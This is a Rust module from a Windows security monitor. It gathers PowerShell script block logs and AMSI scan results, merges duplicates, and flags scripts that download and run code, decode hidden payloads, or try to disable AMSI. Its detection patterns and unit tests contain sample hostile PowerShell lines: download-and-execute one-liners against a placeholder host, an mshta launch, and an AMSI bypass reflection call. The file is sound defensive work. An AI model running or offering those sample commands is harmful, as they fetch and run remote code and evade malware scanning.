//! The scripts run while the live monitor watches: what PowerShell runs (its script blocks, event
//! 4104 of Microsoft-Windows-PowerShell) and what each antimalware scan saw (AMSI, event 1101 of
//! Microsoft-Antimalware-Scan-Interface): PowerShell, VBScript and JScript, Office macros, .NET
//! assemblies loaded from memory.
//!
//! As administrator only (etw.rs). PowerShell writes every script block only when its "script block
//! logging" policy is on; otherwise only the blocks it finds suspicious itself. AMSI gives at most
//! 32 KB of each content (the antimalware program's own limit): text is kept up to MAX_TEXT
//! characters, binary content (a .NET assembly) by its size and SHA-256 only.
//!
//! The same text run again by the same program is kept once (counted). A script that runs a
//! script host the way malware does, or that the antimalware program reports as malicious, is a
//! point of interest.

use std::collections::{HashMap, VecDeque};
use std::hash::{Hash, Hasher};
use std::sync::{Arc, Mutex, MutexGuard};

use sha2::{Digest, Sha256};

/// Characters of each script kept.
pub const MAX_TEXT: usize = 64 * 1024;
/// Characters of script text kept in all; the oldest scripts are forgotten beyond.
const MAX_TOTAL_TEXT: usize = 64 * 1024 * 1024;
/// Scripts kept, the most recent.
pub const MAX_KEPT: usize = 50_000;
/// Script blocks in several parts waiting for their other parts, at most.
const MAX_PENDING: usize = 1_000;
/// AMSI_RESULT_DETECTED: the antimalware program found the content malicious.
const AMSI_RESULT_DETECTED: u64 = 32_768;

/// Where a script was seen.
pub const SCRIPT_BLOCK: &str = "PowerShell script block log";
pub const AMSI: &str = "Antimalware scan (AMSI)";

/// A script run.
#[derive(Clone, Debug)]
pub struct Script {
    pub pid: u32,
    pub program: Arc<str>,
    /// FILETIME (UTC) of the first and the last time it ran.
    pub time: u64,
    pub last: u64,
    /// Times it ran (the same text by the same program).
    pub count: u32,
    /// What ran it: "PowerShell", "VBScript", "JScript", "Office macro (VBA)", ".NET assembly loaded from memory"...
    pub language: &'static str,
    /// Where it was seen (SCRIPT_BLOCK, AMSI, or both).
    pub sources: Vec<&'static str>,
    /// The script's file, when it came from one.
    pub file: String,
    /// The text (at most MAX_TEXT characters), None for binary content.
    pub text: Option<Arc<str>>,
    /// Its whole size in bytes, as the program had it.
    pub size: u64,
    /// SHA-256 of binary content.
    pub sha256: Option<String>,
    /// Why it deserves a look, when it does.
    pub reason: Option<String>,
}

/// Upper-case program, and a hash of the content.
type ScriptId = (Box<str>, u64);

#[derive(Default)]
struct Inner {
    list: VecDeque<(ScriptId, Script)>,
    /// Each script's number: `first` + its index in `list`
    index: HashMap<ScriptId, u64>,
    /// Number of the first script in `list`
    first: u64,
    text: usize,
    version: u64,
    dropped: u64,
}

pub struct ScriptLog {
    inner: Mutex<Inner>,
}

/// A script as an event gives it, before it is kept.
pub struct Seen<'a> {
    pub pid: u32,
    pub program: &'a Arc<str>,
    pub time: u64,
    pub language: &'static str,
    pub source: &'static str,
    pub file: &'a str,
    pub content: Content,
    /// Its whole size in bytes, as the program had it.
    pub size: u64,
    /// The antimalware program found it malicious.
    pub malicious: bool,
}

/// What a scan saw.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Content {
    Text(String),
    /// Binary content: its size and SHA-256
    Binary(u64, String),
}

impl ScriptLog {
    pub fn new() -> Arc<ScriptLog> {
        Arc::new(ScriptLog { inner: Mutex::new(Inner::default()) })
    }

    fn lock(&self) -> MutexGuard<'_, Inner> {
        self.inner.lock().unwrap_or_else(|e| e.into_inner())
    }

    pub fn version(&self) -> u64 {
        self.lock().version
    }

    pub fn len(&self) -> usize {
        self.lock().list.len()
    }

    /// Scripts forgotten because there were too many.
    pub fn dropped(&self) -> u64 {
        self.lock().dropped
    }

    /// The scripts, oldest first.
    pub fn list(&self) -> Vec<Script> {
        self.lock().list.iter().map(|(_, s)| s.clone()).collect()
    }

    /// A script seen. Returns it when it is new and deserves a look.
    pub fn add(&self, s: Seen) -> Option<Script> {
        let mut h = std::collections::hash_map::DefaultHasher::new();
        let (text, sha256) = match s.content {
            Content::Text(t) => {
                t.hash(&mut h);
                let text: String = if t.chars().count() > MAX_TEXT { t.chars().take(MAX_TEXT).collect() } else { t };
                (Some(Arc::<str>::from(text)), None)
            }
            Content::Binary(_, sha) => {
                sha.hash(&mut h);
                (None, Some(sha))
            }
        };
        let key = h.finish();
        let id = (s.program.to_uppercase().into_boxed_str(), key);
        let mut i = self.lock();
        if let Some(&n) = i.index.get(&id) {
            let at = (n - i.first) as usize;
            let e = &mut i.list[at].1;
            e.count += 1;
            e.last = e.last.max(s.time);
            if !e.sources.contains(&s.source) {
                e.sources.push(s.source);
            }
            if s.malicious && !e.reason.as_deref().is_some_and(|r| r.contains(MALICIOUS)) {
                let r = match e.reason.take() {
                    Some(r) => format!("{}; {}", MALICIOUS, r),
                    None => MALICIOUS.to_string(),
                };
                e.reason = Some(r);
                let e = e.clone();
                i.version += 1;
                return Some(e);
            }
            i.version += 1;
            return None;
        }
        let mut reason = text.as_deref().and_then(script_reason).map(str::to_string);
        if s.malicious {
            reason = Some(match reason {
                Some(r) => format!("{}; {}", MALICIOUS, r),
                None => MALICIOUS.to_string(),
            });
        }
        let script = Script {
            pid: s.pid,
            program: s.program.clone(),
            time: s.time,
            last: s.time,
            count: 1,
            language: s.language,
            sources: vec![s.source],
            file: s.file.to_string(),
            text,
            size: s.size,
            sha256,
            reason,
        };
        i.text += script.text.as_deref().map_or(0, str::len);
        let n = i.first + i.list.len() as u64;
        i.index.insert(id.clone(), n);
        i.list.push_back((id, script.clone()));
        while i.list.len() > MAX_KEPT || (i.text > MAX_TOTAL_TEXT && i.list.len() > 1) {
            let Some((old_id, old)) = i.list.pop_front() else { break };
            i.text -= old.text.as_deref().map_or(0, str::len);
            i.index.remove(&old_id);
            i.first += 1;
            i.dropped += 1;
        }
        i.version += 1;
        script.reason.is_some().then_some(script)
    }
}

/// Why the antimalware program's verdict deserves a look.
pub const MALICIOUS: &str = "The antimalware scan found it malicious";

/// Whole word `w` (lower case) in `text` (lower case).
fn has_word(text: &str, w: &str) -> bool {
    let b = text.as_bytes();
    text.match_indices(w).any(|(i, _)| {
        let before = i == 0 || !(b[i - 1].is_ascii_alphanumeric() || b[i - 1] == b'-' || b[i - 1] == b'_');
        let j = i + w.len();
        let after = j >= b.len() || !(b[j].is_ascii_alphanumeric() || b[j] == b'-' || b[j] == b'_');
        before && after
    })
}

/// A line of code without its quoted strings: what it runs, not the names it mentions.
fn without_strings(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    let mut quote = None;
    for c in line.chars() {
        match quote {
            Some(q) if c == q => quote = None,
            Some(_) => {}
            None if c == '\'' || c == '"' => quote = Some(c),
            None => out.push(c),
        }
    }
    out
}

/// Why a script's text deserves a look: a line starts a script host the way malware often does
/// (rules::script_reason, made for command lines), or runs code it downloads or decodes; or it
/// turns off the antimalware scan. Line by line, so that a module that only lists the names of
/// its commands (Invoke-Expression, Invoke-WebRequest...) is not taken for one that runs them.
pub fn script_reason(text: &str) -> Option<&'static str> {
    let t = text.to_lowercase();
    if t.contains("amsiutils") || t.contains("amsiinitfailed") || t.contains("amsiscanbuffer") {
        return Some("Tries to turn off the antimalware scan (AMSI)");
    }
    for line in t.lines() {
        if let Some(r) = crate::rules::script_reason(line) {
            return Some(r);
        }
        let code = without_strings(line);
        let runs = has_word(&code, "iex") || code.contains("invoke-expression") || code.contains("reflection.assembly]::load");
        if !runs {
            continue;
        }
        let downloads = ["downloadstring", "downloaddata", "downloadfile", "net.webclient", "invoke-webrequest", "invoke-restmethod"]
            .iter()
            .any(|w| code.contains(w))
            || has_word(&code, "iwr")
            || has_word(&code, "irm");
        if downloads {
            return Some("Runs code it downloads (without saving it as a file)");
        }
        if code.contains("frombase64string") {
            return Some("Runs code it decodes first (hidden in the script)");
        }
    }
    None
}

/// The language of an AMSI scan, from the name of the program that asked for it.
pub fn amsi_language(app: &str) -> &'static str {
    let a = app.to_lowercase();
    if a.starts_with("powershell") {
        "PowerShell"
    } else if a.starts_with("vbscript") {
        "VBScript"
    } else if a.starts_with("jscript") {
        "JScript"
    } else if a.contains("vba") {
        "Office macro (VBA)"
    } else if a.contains("excel") || a.contains("xlm") {
        "Excel 4.0 macro"
    } else if a.starts_with("dotnet") || a.starts_with("coreclr") {
        ".NET assembly loaded from memory"
    } else if a.contains("wmi") {
        "WMI"
    } else {
        "Other (antimalware scan)"
    }
}

/// The content of an AMSI scan: UTF-16 text, or binary (a .NET assembly) by its size and SHA-256.
pub fn amsi_content(bytes: &[u8], language: &str) -> Content {
    let binary = || Content::Binary(bytes.len() as u64, Sha256::digest(bytes).iter().map(|b| format!("{:02x}", b)).collect());
    if language.starts_with(".NET") || bytes.starts_with(b"MZ") || !bytes.len().is_multiple_of(2) {
        return binary();
    }
    let units: Vec<u16> = bytes.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect();
    let text = String::from_utf16_lossy(&units);
    let bad = text.chars().filter(|&c| c == '\u{FFFD}' || (c.is_control() && !matches!(c, '\t' | '\r' | '\n'))).count();
    // Text, unless more than 1 character in 100 is a control character or not valid
    if bad * 100 > text.chars().count().max(1) {
        return binary();
    }
    Content::Text(text.trim_end_matches('\0').to_string())
}

/// A malicious verdict of the antimalware program (AMSI_RESULT).
pub fn amsi_malicious(result: u64) -> bool {
    result >= AMSI_RESULT_DETECTED
}

/// Whether PowerShell's "script block logging" policy is on: PowerShell then writes every script
/// block it runs, not only the ones it finds suspicious.
pub fn script_block_logging() -> bool {
    [r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging", r"HKCU\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"]
        .iter()
        .any(|k| crate::win::RegKey::open_path(k).and_then(|k| k.dword("EnableScriptBlockLogging")) == Some(1))
}

/// PowerShell writes a long script block in several events: they are put together here, by
/// process and script block ID.
#[derive(Default)]
pub struct Parts {
    pending: HashMap<(u32, String), Partial>,
}

struct Partial {
    parts: Vec<Option<String>>,
    time: u64,
}

impl Parts {
    /// Part `number` (from 1) of `total` of a script block. Returns the whole text once every
    /// part came, with the time of the first.
    pub fn add(&mut self, pid: u32, id: &str, number: u32, total: u32, text: String, time: u64) -> Option<(String, u64)> {
        if total <= 1 {
            return Some((text, time));
        }
        if number == 0 || number > total {
            return None;
        }
        let key = (pid, id.to_string());
        if !self.pending.contains_key(&key) && self.pending.len() >= MAX_PENDING {
            // The oldest blocks lost a part on the way
            let mut times: Vec<u64> = self.pending.values().map(|p| p.time).collect();
            times.sort_unstable();
            let cut = times[times.len() / 2];
            self.pending.retain(|_, p| p.time > cut);
        }
        let p = self.pending.entry(key.clone()).or_insert_with(|| Partial { parts: vec![None; total as usize], time });
        if p.parts.len() != total as usize {
            return None;
        }
        p.time = p.time.min(time);
        p.parts[number as usize - 1] = Some(text);
        if p.parts.iter().all(Option::is_some) {
            let p = self.pending.remove(&key)?;
            let whole: String = p.parts.into_iter().flatten().collect();
            return Some((whole, p.time));
        }
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The parts of a script block come in any order, mixed with other blocks.
    #[test]
    fn script_block_parts() {
        let mut p = Parts::default();
        assert_eq!(p.add(1, "a", 1, 1, "whole".into(), 5), Some(("whole".to_string(), 5)));
        assert_eq!(p.add(1, "b", 2, 3, "two ".into(), 7), None);
        assert_eq!(p.add(2, "b", 1, 3, "other process ".into(), 6), None);
        assert_eq!(p.add(1, "b", 1, 3, "one ".into(), 6), None);
        assert_eq!(p.add(1, "b", 3, 3, "three".into(), 8), Some(("one two three".to_string(), 6)));
        // Done: a late copy of a part starts a new block that never ends
        assert_eq!(p.add(1, "b", 4, 3, "bad".into(), 9), None);
        assert_eq!(p.pending.len(), 1);
        // Too many blocks waiting: the oldest are given up
        for i in 0..MAX_PENDING as u64 + 10 {
            p.add(3, &i.to_string(), 1, 2, String::new(), 100 + i);
        }
        assert!(p.pending.len() <= MAX_PENDING);
    }

    /// AMSI content: UTF-16 text, or binary given by its size and hash.
    #[test]
    fn amsi_text_or_binary() {
        let utf16 = |s: &str| s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect::<Vec<u8>>();
        assert_eq!(amsi_content(&utf16("Write-Output 'héllo'\r\n"), "PowerShell"), Content::Text("Write-Output 'héllo'\r\n".into()));
        let mut pe = b"MZ\x90\0\x03\0\0\0\x04\0\0\0\xff\xff\0\0".to_vec();
        pe.extend(vec![0u8; 100]);
        match amsi_content(&pe, ".NET assembly loaded from memory") {
            Content::Binary(n, sha) => assert!(n == 116 && sha.len() == 64),
            t => panic!("{:?}", t),
        }
        // Binary bytes that are not a program
        let mut noise = Vec::new();
        for i in 0..200u32 {
            noise.extend([(i * 7) as u8, 0, 1, 0]);
        }
        assert!(matches!(amsi_content(&noise, "VBScript"), Content::Binary(..)));
        assert!(matches!(amsi_content(&[1, 2, 3], "JScript"), Content::Binary(3, _)));
        assert_eq!(amsi_language("PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0.26100.1"), "PowerShell");
        assert_eq!(amsi_language("OFFICE_VBA"), "Office macro (VBA)");
        assert_eq!(amsi_language("DotNet"), ".NET assembly loaded from memory");
        assert!(amsi_malicious(32768) && !amsi_malicious(1));
    }

    #[test]
    fn script_reasons() {
        assert!(script_reason("IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')").is_some());
        assert!(script_reason("$s=[Convert]::FromBase64String($b); Invoke-Expression ([Text.Encoding]::UTF8.GetString($s))").is_some());
        assert!(script_reason("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')").is_some());
        assert!(script_reason("Start-Process mshta.exe http://x/a.hta").is_some());
        assert!(script_reason("powershell -enc SQBFAFgA").is_some());
        // Ordinary scripts, and a module that lists the commands it brings
        assert_eq!(script_reason("Get-ChildItem C:\\ | Out-File -Encoding utf8 list.txt"), None);
        let manifest = "@{\r\nAuthor = \"PowerShell\"\r\nCmdletsToExport = @(\r\n  'Invoke-Expression', 'Invoke-RestMethod', 'Invoke-WebRequest', 'Write-Output')\r\n}";
        assert_eq!(script_reason(manifest), None);
        assert_eq!(script_reason("Invoke-WebRequest https://x/file.zip -OutFile file.zip"), None);
        assert_eq!(script_reason("$index = 1; $complex = $true"), None);
    }

    /// The same text of the same program is kept once; a malicious verdict is reported.
    #[test]
    fn scripts_are_kept_once() {
        let log = ScriptLog::new();
        let ps: Arc<str> = Arc::from(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe");
        let seen = |text: &str, source: &'static str, malicious: bool| Seen {
            pid: 5,
            program: &ps,
            time: 10,
            language: "PowerShell",
            source,
            file: "",
            content: Content::Text(text.into()),
            size: text.len() as u64 * 2,
            malicious,
        };
        assert!(log.add(seen("Get-Date", AMSI, false)).is_none());
        assert!(log.add(seen("Get-Date", SCRIPT_BLOCK, false)).is_none());
        assert_eq!(log.len(), 1);
        let s = &log.list()[0];
        assert_eq!((s.count, s.sources.len()), (2, 2));
        let flagged = log.add(seen("iex (iwr http://x/a)", AMSI, false)).expect("flagged");
        assert!(flagged.reason.is_some());
        assert!(log.add(seen("iex (iwr http://x/a)", AMSI, false)).is_none(), "reported once");
        let bad = log.add(seen("Get-Date", AMSI, true)).expect("malicious");
        assert!(bad.reason.as_deref().is_some_and(|r| r.starts_with(MALICIOUS)));
        // A long text is cut
        let long = "x".repeat(MAX_TEXT + 10);
        log.add(seen(&long, AMSI, false));
        let s = log.list().pop().unwrap();
        assert_eq!(s.text.as_deref().map(str::len), Some(MAX_TEXT));
        assert_eq!(s.size, (MAX_TEXT as u64 + 10) * 2);
    }
}
